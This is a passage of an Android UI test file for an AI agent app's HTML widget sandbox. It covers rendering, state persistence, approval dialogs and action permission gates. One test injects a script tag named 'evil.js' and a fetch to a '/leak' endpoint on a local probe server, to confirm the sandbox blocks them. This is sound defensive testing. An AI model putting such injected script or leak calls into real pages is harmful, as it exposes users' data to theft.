package com.luckyagent.android.ui.components

import android.graphics.Bitmap
import android.os.Looper
import android.view.View
import android.view.ViewGroup
import android.view.inspector.WindowInspector
import android.webkit.WebView
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.safeDrawingPadding
import androidx.compose.material3.Surface
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.test.assertIsDisplayed
import androidx.compose.ui.test.assertIsEnabled
import androidx.compose.ui.test.assertIsNotEnabled
import androidx.compose.ui.test.assertIsNotSelected
import androidx.compose.ui.test.assertIsSelected
import androidx.compose.ui.test.isDisplayed
import androidx.compose.ui.test.junit4.createComposeRule
import androidx.compose.ui.test.onNodeWithContentDescription
import androidx.compose.ui.test.onNodeWithText
import androidx.compose.ui.test.performClick
import androidx.compose.ui.unit.dp
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.filters.SdkSuppress
import androidx.test.platform.app.InstrumentationRegistry
import com.luckyagent.android.data.openui.OpenUiAction
import com.luckyagent.android.data.openui.OpenUiDelta
import com.luckyagent.android.data.openui.OpenUiNode
import com.luckyagent.android.data.openui.asOpenUiDelta
import com.luckyagent.android.data.openui.htmlSource
import com.luckyagent.android.data.openui.mergePatch
import com.luckyagent.android.perf.PerfProbe
import com.luckyagent.android.ui.ChatBubble
import com.luckyagent.android.ui.terminalMonitor
import com.luckyagent.android.ui.OpenUiWidgetStateStore
import com.luckyagent.android.ui.theme.CloverTheme
import kotlinx.serialization.json.Json
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import kotlinx.coroutines.launch
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.put
import okhttp3.HttpUrl.Companion.toHttpUrl
import okhttp3.Interceptor
import okhttp3.OkHttpClient
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import java.io.File
import java.net.InetAddress
import java.net.ServerSocket
import java.net.SocketException
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

@RunWith(AndroidJUnit4::class)
@SdkSuppress(minSdkVersion = 29)
class OpenUiSandboxE2ETest {
    private val fixtureJson = Json { ignoreUnknownKeys = true }

    @get:Rule
    val compose = createComposeRule()

    @Test
    fun inlineHtmlParsesOnDemandOffMainAndDropsSupersededDocuments() {
        val probe = PerfProbe.shared
        val previousEnabled = probe.enabled
        val previousSink = probe.sink
        val main = Looper.getMainLooper().thread
        val parses = CopyOnWriteArrayList<Thread>()
        val replacing = CountDownLatch(1)
        val release = CountDownLatch(1)
        var active by mutableStateOf(false)
        var streaming by mutableStateOf(false)
        var source by mutableStateOf("<p>hidden</p>")
        fun expectDeferred() {
            compose.waitForIdle()
            assertNull(webView())
            assertEquals(0, parses.size)
        }
        fun awaitDocument(label: String) = compose.waitUntil(15_000) {
            javascript("document.querySelector('p') && document.querySelector('p').textContent") == "\"$label\""
        }
        try {
            probe.sink = { sample ->
                previousSink?.invoke(sample)
                if (sample.section == "html.parse") {
                    parses.add(Thread.currentThread())
                    // Hold a real parse off the UI thread while a newer document replaces it.
                    if (parses.size == 2 && Thread.currentThread() !== main) {
                        replacing.countDown()
                        release.await(10, TimeUnit.SECONDS)
                    }
                }
            }
            probe.enabled = true
            compose.setContent {
                SandboxHost {
                    OpenUiHtmlSandbox(
                        treeId = "parse", nodeId = "card", source = source, baseUrl = "",
                        dataPatch = null, initialState = null, allowExternalImages = false,
                        canSendAction = false, active = active, streaming = streaming, headers = emptyMap(),
                        readWidgetState = { null }, writeWidgetState = { _, _ -> false },
                        onStructuredAction = { false }, onNotice = {},
                    )
                }
            }
            expectDeferred()
            compose.runOnIdle { active = true; streaming = true; source = "<p>partial</p>" }
            expectDeferred()
            compose.runOnIdle { streaming = false; source = "x".repeat(INLINE_HTML_ACTIVE_LIMIT + 1) }
            expectDeferred()
            compose.runOnIdle { source = "<p>first</p>" }
            awaitDocument("first")
            assertEquals(1, parses.size)
            assertTrue(parses.single() !== main)

            compose.runOnIdle { source = "<p>superseded</p>" }
            compose.waitForIdle()
            assertTrue("Replacement parser did not start", replacing.await(5, TimeUnit.SECONDS))
            assertNull("Old document remained mounted under new inputs", webView())
            compose.runOnIdle { source = "<p>latest</p>" }
            compose.waitForIdle()
            release.countDown()
            awaitDocument("latest")
            compose.runOnIdle { active = false }
            compose.waitUntil(5_000) { webView() == null }
            compose.runOnIdle { active = true }
            awaitDocument("latest")
            assertEquals(3, parses.size)
            assertTrue(parses.none { it === main })
        } finally {
            release.countDown()
            probe.sink = previousSink
            probe.enabled = previousEnabled
        }
    }

    @Test
    fun terminalReadsOnlyOnTapAndResumesAfterRemount() {
        val id = "shell-12345678-1234-1234-1234-123456789abc"
        val tree = ChatBubble(
            id = "step", role = "tool", content = "", toolDone = true, toolName = "terminal",
            toolArgs = """{"background":true}""", toolSuccess = true,
            toolOutput = "task_id=$id\nbackground terminal started",
        ).terminalMonitor(allowCancel = false)!!.openUi!!
        val calls = CopyOnWriteArrayList<String>()
        val store = OpenUiWidgetStateStore()
        var active by mutableStateOf(true)
        compose.setContent {
            SandboxHost {
                OpenUiTree(
                    tree = tree, interactive = true, active = active, onAction = { _, _ -> },
                    readWidgetState = { key -> store.read("a", tree.treeId, key) },
                    writeWidgetState = { key, raw -> store.write("a", tree.treeId, key, raw) },
                    onOpenUiInvoke = { call ->
                        calls += call.operation + call.paramsJson
                        val response = when (calls.size) {
                            1 -> """{"task_id":"$id","offset":0,"next_offset":4,"chunk":"<br>","state":"running","total_bytes":4}"""
                            2 -> null
                            else -> """{"task_id":"$id","offset":4,"next_offset":8,"chunk":"oops","state":"exited","exit_code":7,"total_bytes":8}"""
                        }
                        call.reply(if (response == null) Result.failure(IllegalStateException("断线")) else Result.success(response))
                    },
                )
            }
        }
        fun waitFor(text: String) = compose.waitUntil(20_000) {
            webView() != null && javascript("document.body.innerText")?.contains(text) == true
        }
        waitFor("查看进度")
        assertTrue(calls.isEmpty())
        javascript("document.getElementById('more').click()")
        waitFor("运行中")
        assertEquals("0", javascript("document.getElementById('log').children.length"))
        assertEquals("true", javascript("document.getElementById('stop').hidden"))
        compose.runOnIdle { active = false }
        compose.waitUntil(10_000) { webView() == null }
        assertEquals(1, calls.size)
        compose.runOnIdle { active = true }
        waitFor("继续查看")
        javascript("document.getElementById('more').click()")
        waitFor("重试读取")
        javascript("document.getElementById('more').click()")
        waitFor("退出码 7")
        assertEquals(3, calls.size)
        assertTrue(calls.all { it.startsWith("terminal.tasks.output") && it.contains(id) })
        assertTrue(calls.drop(1).all { it.contains("\"offset\":4") })
        assertNull(store.read("other", tree.treeId, "output"))
    }

    @Test
    fun teachingFixtureRendersWithZeroNetworkRequestsAndSavesStateAcrossUnmountRemount() {
        val tree = loadFixtureDelta("01_teaching.json")
        val store = OpenUiWidgetStateStore()
        var active by mutableStateOf(true)
        LocalProbeServer { "text/plain" to "blocked".toByteArray() }.use { probe ->
            compose.setContent {
                SandboxHost {
                    OpenUiTree(
                        tree = tree,
                        interactive = true,
                        onAction = { _, _ -> },
                        active = active,
                        readWidgetState = { id -> store.read("s1", tree.treeId, id) },
                        writeWidgetState = { id, raw -> store.write("s1", tree.treeId, id, raw) },
                    )
                }
            }
            assertSingleSandbox("二分查找边界实验室")
            compose.onNodeWithText("解释 mid 取整").assertIsDisplayed()
            compose.waitUntil(15_000) {
                webView() != null && javascript("document.getElementById('status')?.textContent")?.contains("第 0 步") == true
            }
            javascript("document.getElementById('step-btn').click()")
            compose.waitUntil(5_000) {
                javascript("document.getElementById('status')?.textContent")?.contains("第 1 步") == true
            }
            waitForWebDraw()
            screenshot("openui-01-teaching")

            // Unmount (simulate LazyColumn scroll away) then remount
            compose.runOnIdle { active = false }
            compose.waitUntil(5_000) { webView() == null }
            compose.runOnIdle { active = true }
            compose.waitUntil(15_000) {
                webView() != null && javascript("document.getElementById('status')?.textContent")?.contains("第 1 步") == true
            }
            assertEquals(0, probe.requestCount)
        }
    }

    @Test
    fun bareWebWidgetClickUsesSameStructuredActionAndPermissionGate() {
        // Exact shape of the observed generated card: no helper script or operation,
        // just a bare onclick with widget_id/action_id/label (synthetic data only).
        val html = """
            <button id="legacy" onclick="this.dataset.result=String(sendAction({widget_id:'card',action_id:'choose',label:'Synthetic'}))">Select</button>
            <button id="namespaced" onclick="this.dataset.result=String(window.LuckyOpenUi.sendAction({widget_id:'card',action_id:'canonical',label:'Canonical'}))">Canonical</button>
            <button id="bad" onclick="this.dataset.result=String(sendAction('arbitrary free text'))">Invalid</button>
            <button id="host" onclick="this.dataset.result=String(sendAction({widget_id:'card',action_id:'install',operation:'installToolDownload'}))">Host write</button>
        """.trimIndent()
        val actions = CopyOnWriteArrayList<OpenUiAction>()
        val notices = CopyOnWriteArrayList<String>()
        var historical by mutableStateOf(false)
        var readOnly by mutableStateOf(false)
        var inFlight by mutableStateOf(false)
        var allowSubmit by mutableStateOf(true)
        compose.setContent {
            SandboxHost {
                val tree = OpenUiDelta(
                    treeId = "synthetic_action",
                    state = "complete",
                    nodes = listOf(OpenUiNode(id = "card", type = "WebWidget", props = buildJsonObject {
                        put("html", html)
                        put("allow_actions", !readOnly)
                    })),
                )
                OpenUiTree(
                    tree = tree, interactive = true, isHistoricalTurn = historical, inFlightAction = inFlight,
                    onStructuredAction = { action ->
                        if (allowSubmit) actions += action
                        allowSubmit
                    },
                    onNotice = { notices += it },
                )
            }
        }
        fun click(id: String): String? =
            javascript("document.getElementById('$id').click();document.getElementById('$id').dataset.result")
        fun expectGate(allowed: Boolean) {
            // Two locked states can both report false before Compose applies the new reason.
            compose.waitForIdle()
            compose.waitUntil(10_000) {
                webView() != null && javascript("window.LuckyOpenUi.canSendAction()") == allowed.toString()
            }
        }
        expectGate(true)
        assertEquals("\"true\"", click("legacy"))
        compose.waitUntil(5_000) { actions.size == 1 }
        assertEquals("synthetic_action", actions[0].treeId)
        assertEquals("card", actions[0].widgetId)
        assertEquals("choose", actions[0].actionId)
        assertEquals("Synthetic", actions[0].values["label"])
        assertTrue(actions[0].operation.isBlank())
        assertEquals("\"true\"", click("namespaced"))
        compose.waitUntil(5_000) { actions.size == 2 }
        assertEquals("canonical", actions[1].actionId)

        assertEquals("\"false\"", click("bad"))
        compose.waitUntil(5_000) { notices.any { it.contains("格式无效") } }
        // Deterministic host write cannot fall through to a model turn; no host is bound here.
        assertEquals("\"false\"", click("host"))
        assertEquals(2, actions.size)

        compose.runOnIdle { allowSubmit = false }
        assertEquals("\"false\"", click("legacy"))
        compose.waitUntil(5_000) { notices.any { it.contains("无法发给模型") } }
        compose.runOnIdle { allowSubmit = true; inFlight = true }
        expectGate(false)
        assertEquals("\"false\"", click("legacy"))
        compose.waitUntil(5_000) { notices.any { it.contains("正在发送") } }
        compose.runOnIdle { inFlight = false; historical = true }
        expectGate(false)
        assertEquals("\"false\"", click("legacy"))
        compose.waitUntil(5_000) { notices.any { it.contains("历史对话") } }
        compose.runOnIdle { historical = false; readOnly = true }
        expectGate(false)
        assertEquals("\"false\"", click("legacy"))
        compose.waitUntil(5_000) { notices.any { it.contains("只读") } }
        assertEquals(2, actions.size)
    }

    @Test
    fun bareDeterministicActionStillRequiresNativeApprovalAndCancellationDoesNotWrite() {
        val html = """<button id="ask" onclick="this.dataset.result=String(sendAction({widget_id:'card',action_id:'share',operation:'createDeliverableLink',payload:{deliverable_id:'synthetic'}}))">Ask</button>"""
        val tree = OpenUiDelta("approve_synthetic", "complete", listOf(
            OpenUiNode(id = "card", type = "WebWidget", policy = "mutate",
                props = buildJsonObject { put("html", html) }),
        ))
        val lifecycle = CopyOnWriteArrayList<String>()
        val modelTurns = CopyOnWriteArrayList<OpenUiAction>()
        compose.setContent {
            SandboxHost {
                val scope = rememberCoroutineScope()
                OpenUiTree(
                    tree = tree, interactive = true,
                    onStructuredAction = { modelTurns += it; true },
                    onOpenUiInvoke = { call ->
                        scope.launch {
                            lifecycle += "prompt:" + call.operation
                            if (call.confirm("Synthetic change", call.paramsJson)) {
                                lifecycle += "write"
                                call.reply(Result.success("{}"))
                            } else {
                                lifecycle += "cancelled"
                                call.reply(Result.failure(IllegalStateException("cancelled")))
                            }
                        }
                    },
                )
            }
        }
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('ask')!==null && !!window.LuckyOpenUi") == "true"
        }
        fun click() {
            assertEquals("\"true\"", javascript("document.getElementById('ask').click();document.getElementById('ask').dataset.result"))
            compose.waitUntil(5_000) { compose.onNodeWithText("确认执行").isDisplayed() }
        }
        click()
        assertEquals(listOf("prompt:createDeliverableLink"), lifecycle.toList())
        compose.onNodeWithText("取消").performClick()
        compose.waitUntil(5_000) { lifecycle.contains("cancelled") }
        assertFalse(lifecycle.contains("write"))
        click()
        assertEquals(listOf("prompt:createDeliverableLink", "cancelled", "prompt:createDeliverableLink"), lifecycle.toList())
        compose.onNodeWithText("确认执行").performClick()
        compose.waitUntil(5_000) { lifecycle.contains("write") }
        assertEquals(1, lifecycle.count { it == "write" })
        assertTrue(modelTurns.isEmpty())
    }

    @Test
    fun entertainmentWidgetEmitsStructuredActionAndQuickReplyConvergesWhenHistorical() {
        val tree = loadFixtureDelta("02_entertainment.json")
        val actions = CopyOnWriteArrayList<OpenUiAction>()
        var isHistorical by mutableStateOf(false)
        compose.setContent {
            SandboxHost {
                OpenUiTree(
                    tree = tree,
                    interactive = true,
                    isHistoricalTurn = isHistorical,
                    onAction = { _, _ -> },
                    onStructuredAction = { action ->
                        actions += action
                        true
                    },
                )
            }
        }
        assertSingleSandbox("和弦节拍器")
        compose.onNodeWithText("Lo-Fi 风格").assertIsDisplayed()
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('submit-beat') != null") == "true"
        }
        javascript("document.querySelector('[data-chord=Cmaj7]').click()")
        javascript("document.getElementById('submit-beat').click()")
        compose.waitUntil(5_000) { actions.isNotEmpty() }
        assertEquals("chord_beat_pad", actions.single().widgetId)
        assertEquals("Cmaj7", actions.single().values["chord"])
        assertEquals("apply_groove", actions.single().operation)
        assertEquals("\"Cmaj7\"", actions.single().payload?.jsonObject?.get("chord")?.toString())
        screenshot("openui-02-entertainment")

        compose.runOnIdle { isHistorical = true }
        compose.onNodeWithText("Lo-Fi 风格").assertIsNotEnabled()
    }

    @Test
    fun gameBoardPersistsMovesAcrossUnmountRemount() {
        val tree = loadFixtureDelta("03_game.json")
        val store = OpenUiWidgetStateStore()
        var active by mutableStateOf(true)
        compose.setContent {
            SandboxHost {
                OpenUiTree(
                    tree = tree,
                    interactive = true,
                    onAction = { _, _ -> },
                    active = active,
                    readWidgetState = { id -> store.read("s1", tree.treeId, id) },
                    writeWidgetState = { id, raw -> store.write("s1", tree.treeId, id, raw) },
                )
            }
        }
        assertSingleSandbox("井字策略棋盘")
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('move-status')?.textContent")?.contains("已落子 1 步") == true
        }
        javascript("document.querySelector('#board button').click()")
        compose.waitUntil(5_000) {
            javascript("document.getElementById('move-status')?.textContent")?.contains("已落子 2 步") == true
        }
        screenshot("openui-03-game")

        compose.runOnIdle { active = false }
        compose.waitUntil(5_000) { webView() == null }
        compose.runOnIdle { active = true }
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('move-status')?.textContent")?.contains("已落子 2 步") == true
        }
    }

    @Test
    fun novelAndDynamicLogicMultiRoundPatchSequencesUpdateLiveDomWithoutReloadAndConvergeActions() {
        val novelFrames = loadFixtureFrames("04_novel.json")
        val logicFrames = loadFixtureFrames("05_dynamic_logic.json")

        var currentTree by mutableStateOf(novelFrames[0])
        compose.setContent {
            SandboxHost {
                OpenUiTree(tree = currentTree, interactive = true, onAction = { _, _ -> })
            }
        }
        assertSingleSandbox("霓虹雨夜：第七区档案")
        compose.onNodeWithText("骇入电网").assertIsEnabled().assertIsNotSelected()
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('act-badge')?.textContent")?.contains("第 1 幕") == true
        }
        javascript("window.__novelNoReload = 'ok'")
        compose.runOnIdle { currentTree = currentTree.mergePatch(novelFrames[1]) }
        compose.waitUntil(5_000) {
            javascript("document.getElementById('act-badge')?.textContent")?.contains("第 2 幕") == true
        }
        assertEquals("\"ok\"", javascript("window.__novelNoReload"))
        compose.onNodeWithText("骇入电网").assertIsDisplayed().assertIsSelected().assertIsNotEnabled()
        screenshot("openui-04-novel")

        // Now render multi-round 05_dynamic_logic sequence and verify 3 rounds without WebView reload
        compose.runOnIdle { currentTree = logicFrames[0] }
        assertSingleSandbox("风控与优惠规则引擎")
        compose.onNodeWithText("叠加会员券").assertIsEnabled().assertIsNotSelected()
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('pipeline-status')?.textContent")?.contains("阶段 1") == true
        }
        javascript("window.__logicNoReload = 'alive'")

        compose.runOnIdle { currentTree = currentTree.mergePatch(logicFrames[1]) }
        compose.waitUntil(5_000) {
            javascript("document.getElementById('pipeline-status')?.textContent")?.contains("阶段 2") == true
        }
        assertEquals("\"alive\"", javascript("window.__logicNoReload"))

        compose.runOnIdle { currentTree = currentTree.mergePatch(logicFrames[2]) }
        compose.waitUntil(5_000) {
            javascript("document.getElementById('pipeline-status')?.textContent")?.contains("阶段 3") == true
        }
        assertEquals("\"alive\"", javascript("window.__logicNoReload"))
        compose.onNodeWithText("叠加会员券").assertIsDisplayed().assertIsSelected().assertIsNotEnabled()
        waitForWebDraw()
        screenshot("openui-05-dynamic-logic")
    }

    @Test
    fun externalImageFixtureBlocksLiveCspProbesEmitsAnnotationPayloadAndProxiesValidPng() {
        LocalProbeServer { path ->
            if (path.endsWith(".png")) "image/png" to pixel else "application/javascript" to "window.__pwned=true".toByteArray()
        }.use { probe ->
            val rawTree = loadFixtureDelta("06_external_image_annotation.json")
            val origNode = rawTree.nodes.first()
            val probedHtml = origNode.htmlSource() +
                "<script src='${probe.base}/evil.js'></script><script>try{fetch('${probe.base}/leak')}catch(e){}</script>"
            val probedProps = JsonObject(origNode.props + ("html" to JsonPrimitive(probedHtml)))
            val probedTree = rawTree.copy(nodes = listOf(origNode.copy(props = probedProps)) + rawTree.nodes.drop(1))
            val actions = CopyOnWriteArrayList<OpenUiAction>()

            compose.setContent {
                SandboxHost {
                    OpenUiTree(
                        tree = probedTree,
                        interactive = true,
                        onAction = { _, _ -> },
                        onStructuredAction = { action ->
                            actions += action
                            true
                        },
                    )
                }
            }
            compose.waitUntil(15_000) {
                webView() != null && javascript("document.getElementById('pin-count')?.textContent")?.contains("0") == true
            }
            // Give the WebView a brief tick for any blocked async probe requests to settle, then assert 0 hits.
            compose.waitForIdle()
            assertEquals("true", javascript("window.__pwned == null"))
            assertEquals(0, probe.requestCount)
            assertTrue(
                javascript("document.getElementById('diagram')?.getAttribute('src')")?.contains("ext-img?url=") == true,
            )

            javascript("document.getElementById('submit-annotation').click()")
            compose.waitUntil(5_000) { actions.isNotEmpty() }
            assertEquals("annotate", actions.single().operation)
            assertEquals("0.42", actions.single().payload?.jsonObject?.get("x")?.toString())
            assertEquals("\"Gateway bottleneck\"", actions.single().payload?.jsonObject?.get("note")?.toString())

            val proxyUrl = htmlExternalImageProxyUrl("https://cdn.example.test/ok.png")!!
            assertEquals("https://cdn.example.test/ok.png", parseExternalImageProxyUrl(proxyUrl))
            val probeHttpUrl = probe.base.toHttpUrl()
            val testClient = OkHttpClient.Builder()
                .followRedirects(false)
                .followSslRedirects(false)
                .addInterceptor(Interceptor { chain ->
                    val original = chain.request()
                    val redirected = original.url.newBuilder()
                        .scheme(probeHttpUrl.scheme)
                        .host(probeHttpUrl.host)
                        .port(probeHttpUrl.port)
                        .build()
                    chain.proceed(original.newBuilder().url(redirected).build())
                })
                .build()
            HtmlResourceLoader(emptyMap(), "", externalImageClient = testClient).use { loader ->
                val res = loader.fetchExternalImage("https://cdn.example.test/ok.png")
                assertEquals("image/png", res.mimeType)
                assertEquals(pixel.size, res.bytes.size)
                assertEquals(1, probe.requestCount)
            }
            screenshot("openui-06-annotation")
        }
    }

    @Test
    fun bridgeContractsDeferStreamingMountEnforceCloneAndUtf8CapAndPreserveStateInFullscreen() {
        val store = OpenUiWidgetStateStore()
        val notices = CopyOnWriteArrayList<String>()
        var streaming by mutableStateOf(true)
        var wsConnected by mutableStateOf(false)
        var actionReturn by mutableStateOf(true)
        val actions = CopyOnWriteArrayList<OpenUiAction>()

        val tree = OpenUiDelta(
            treeId = "t_bridge_e2e",
            state = "waiting_input",
            nodes = listOf(
                com.luckyagent.android.data.openui.OpenUiNode(
                    id = "widget_1",
                    type = "WebWidget",
                    policy = "mutate",
                    props = buildJsonObject {
                        put("title", "交互沙盒")
                        put(
                            "html",
                            """
                            <div id='box'>ready</div>
                            <script>
                              window.__testProbe = function() {
                                var a = { count: 1 };
                                var okSmall = window.LuckyOpenUi.saveState(a);
                                a.count = 999;
                                var restored = window.LuckyOpenUi.restoreState();
                                var big = window.LuckyOpenUi.saveState({ text: '中'.repeat(25000) });
                                var canSend = window.LuckyOpenUi.canSendAction();
                                var sent = window.LuckyOpenUi.sendAction({ operation: 'ping' });
                                return JSON.stringify({
                                  okSmall: okSmall,
                                  restoredCount: restored && restored.count,
                                  big: big,
                                  canSend: canSend,
                                  sent: sent
                                });
                              };
                            </script>
                            """.trimIndent(),
                        )
                    },
                ),
            ),
        )

        compose.setContent {
            SandboxHost {
                OpenUiTree(
                    tree = tree,
                    interactive = true,
                    wsConnected = wsConnected,
                    streaming = streaming,
                    onAction = { _, _ -> },
                    onNotice = { notices += it },
                    readWidgetState = { id -> store.read("s1", tree.treeId, id) },
                    writeWidgetState = { id, raw -> store.write("s1", tree.treeId, id, raw) },
                    onStructuredAction = { action ->
                        actions += action
                        actionReturn
                    },
                )
            }
        }

        // Streaming defers WebView mount until complete
        compose.waitForIdle()
        assertNull(webView())

        compose.runOnIdle { streaming = false }
        compose.waitUntil(15_000) {
            webView() != null && javascript("typeof window.__testProbe") == "\"function\""
        }

        // While disconnected, canSendAction() and sendAction() are false and surface notice
        val blockedResult = Json.parseToJsonElement(
            javascript("window.__testProbe()")!!.trim('"').replace("\\\"", "\""),
        ).jsonObject
        assertEquals("true", blockedResult["okSmall"]?.toString())
        assertEquals("1", blockedResult["restoredCount"]?.toString())
        assertEquals("false", blockedResult["big"]?.toString())
        assertEquals("false", blockedResult["canSend"]?.toString())
        assertEquals("false", blockedResult["sent"]?.toString())
        compose.waitUntil(5_000) { notices.isNotEmpty() }
        assertTrue(actions.isEmpty())

        // Connected + onStructuredAction returns false -> synchronous sendAction() returns false
        compose.runOnIdle {
            wsConnected = true
            actionReturn = false
        }
        compose.waitUntil(5_000) { javascript("window.LuckyOpenUi.canSendAction()") == "true" }
        assertEquals("false", javascript("window.LuckyOpenUi.sendAction({operation:'ping'})"))

        // Connected + onStructuredAction returns true -> synchronous sendAction() returns true
        compose.runOnIdle { actionReturn = true }
        assertEquals("true", javascript("window.LuckyOpenUi.sendAction({operation:'ping'})"))
        assertFalse(actions.isEmpty())

        // Opening fullscreen waits for the inline WebView to flush its state.
        compose.onNodeWithContentDescription("全屏查看").performClick()
        val closePreview = compose.onNodeWithContentDescription("关闭 HTML 预览")
        compose.waitUntil(5_000) { closePreview.isDisplayed() }
        closePreview.assertIsDisplayed()
        compose.waitUntil(15_000) {
            webView() != null && javascript("window.LuckyOpenUi && window.LuckyOpenUi.restoreState()?.count") == "1"
        }
        assertEquals("true", javascript("window.LuckyOpenUi.saveState({ count: 7 })"))
        compose.onNodeWithContentDescription("关闭 HTML 预览").performClick()
        compose.waitUntil(5_000) {
            webView() != null && javascript("window.LuckyOpenUi && window.LuckyOpenUi.restoreState()?.count") == "7"
        }
    }

    @Test
    fun inlineAndFullscreenHonorPolicyAndWaitForConfirmedSlowWrites() {
        val node = com.luckyagent.android.data.openui.OpenUiNode(
            id = "w", type = "WebWidget", policy = "mutate",
            props = buildJsonObject { put("html", "<p>File</p>") },
        )
        val tree = OpenUiDelta("host-confirm", "waiting_input", listOf(node))
        val calls = CopyOnWriteArrayList<String>()
        val lifecycle = CopyOnWriteArrayList<String>()
        var writable by mutableStateOf(false)
        compose.setContent {
            SandboxHost {
                val scope = rememberCoroutineScope()
                OpenUiTree(
                    tree = if (writable) tree else tree.copy(nodes = listOf(node.copy(policy = "readonly"))),
                    interactive = true,
                    onAction = { _, _ -> },
                    onOpenUiInvoke = { call ->
                        calls += call.operation
                        scope.launch {
                            lifecycle += "prompt"
                            if (call.confirm("创建文件分享链接", call.paramsJson)) {
                                lifecycle += "confirmed"
                                // Compose's test clock can advance faster than the WebView's wall clock.
                                withContext(Dispatchers.IO) { delay(31_000) }
                                call.reply(Result.success("""{"id":"late"}"""))
                            } else {
                                lifecycle += "cancelled"
                                call.reply(Result.failure(IllegalStateException("cancelled")))
                            }
                        }
                    },
                )
            }
        }
        val invoke = """
            window.testReply = 'pending';
            window.LuckyOpenUi.invoke('createDeliverableLink',{deliverable_id:'d1'})
              .then(v=>window.testReply=v.id).catch(()=>window.testReply='rejected');
            true
        """.trimIndent()
        fun checkReadOnly() {
            compose.waitUntil(15_000) { webView() != null && javascript("!!window.LuckyOpenUi") == "true" }
            assertEquals("true", javascript(invoke))
            compose.waitUntil(5_000) { javascript("window.testReply") == "\"rejected\"" }
            assertEquals("false", javascript("window.LuckyOpenUi.sendAction({operation:'createDeliverableLink'})"))
            assertTrue(calls.isEmpty())
        }
        checkReadOnly()
        compose.onNodeWithContentDescription("全屏查看").performClick()
        compose.waitUntil(5_000) { compose.onNodeWithContentDescription("关闭 HTML 预览").isDisplayed() }
        checkReadOnly()
        compose.runOnIdle { writable = true }
        compose.waitUntil(10_000) { javascript("window.LuckyOpenUi && window.LuckyOpenUi.canSendAction()") == "true" }
        assertEquals("true", javascript(invoke))
        compose.waitUntil(15_000) {
            compose.onNodeWithText("确认执行").isDisplayed() || javascript("window.testReply") == "\"rejected\""
        }
        assertEquals(listOf("createDeliverableLink"), calls.toList())
        assertEquals(listOf("prompt"), lifecycle.toList())
        compose.onNodeWithText("确认执行").assertIsDisplayed()
        val started = android.os.SystemClock.elapsedRealtime()
        compose.onNodeWithText("确认执行").performClick()
        compose.waitUntil(50_000) { javascript("window.testReply") == "\"late\"" }
        assertTrue(android.os.SystemClock.elapsedRealtime() - started >= 30_000)
        assertEquals(listOf("createDeliverableLink"), calls.toList())
    }

    @Test
    fun darkModeFullscreenDialogUsesDarkIonSurfaceBackground() {
        val tree = OpenUiDelta(
            treeId = "t_dark_dialog",
            state = "complete",
            nodes = listOf(
                com.luckyagent.android.data.openui.OpenUiNode(
                    id = "dark_w",
                    type = "WebWidget",
                    props = buildJsonObject {
                        put("title", "暗色卡片")
                        put("html", "<p id='txt'>Dark mode text</p>")
                    },
                ),
            ),
        )
        compose.setContent {
            CloverTheme(darkTheme = true) {
                Surface(Modifier.fillMaxSize()) {
                    Column(Modifier.fillMaxSize().safeDrawingPadding().padding(12.dp)) {
                        OpenUiTree(tree = tree, interactive = true, onAction = { _, _ -> })
                    }
                }
            }
        }
        compose.waitUntil(15_000) {
            webView() != null && javascript("document.getElementById('txt')?.textContent") == "\"Dark mode text\""
        }
        val inlineView = requireNotNull(webView())
        compose.onNodeWithContentDescription("全屏查看").performClick()
        val closePreview = compose.onNodeWithContentDescription("关闭 HTML 预览")
        compose.waitUntil(15_000) {
            closePreview.isDisplayed() && webView()?.let { it !== inlineView } == true &&
                javascript("window.LuckyOpenUi && window.LuckyOpenUi.getTheme().isDark") == "true"
        }
        closePreview.performClick()
    }

    private fun assertSingleSandbox(title: String) {
        // The inline document is prepared off main. Check the mounted card, not the spacer.
        compose.waitUntil(15_000) { compose.onNodeWithContentDescription("全屏查看").isDisplayed() }
        // HTML widgets own their content. The surrounding Compose card must not repeat the title.
        compose.onNodeWithText(title).assertDoesNotExist()
        compose.onNodeWithContentDescription("全屏查看").assertIsDisplayed()
    }

    private fun loadFixtureDelta(name: String): OpenUiDelta {
        val raw = InstrumentationRegistry.getInstrumentation().context.assets.open("openui_fixtures/$name")
            .bufferedReader().use { it.readText() }
        return requireNotNull(fixtureJson.parseToJsonElement(raw).asOpenUiDelta())
    }

    private fun loadFixtureFrames(name: String): List<OpenUiDelta> {
        val raw = InstrumentationRegistry.getInstrumentation().context.assets.open("openui_fixtures/$name")
            .bufferedReader().use { it.readText() }
        val arr = fixtureJson.parseToJsonElement(raw).jsonObject["frames"] as JsonArray
        return arr.mapNotNull { it.asOpenUiDelta() }
    }

    private val pixel
        get() = android.util.Base64.decode(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAC0lEQVR4nGP4DwQACfsD/fteaysAAAAASUVORK5CYII=",
            android.util.Base64.DEFAULT,
        )

    private class LocalProbeServer(private val response: (String) -> Pair<String, ByteArray>?) : java.io.Closeable {
        private val socket = ServerSocket(0, 8, InetAddress.getByName("127.0.0.1"))
        val base = "http://127.0.0.1:${socket.localPort}"
        @Volatile var requestCount = 0
        private val thread = Thread {
            try {
                while (!socket.isClosed) socket.accept().use { client ->
                    requestCount += 1
                    client.soTimeout = 3000
                    val reader = client.getInputStream().bufferedReader()
                    val request = reader.readLine() ?: return@use
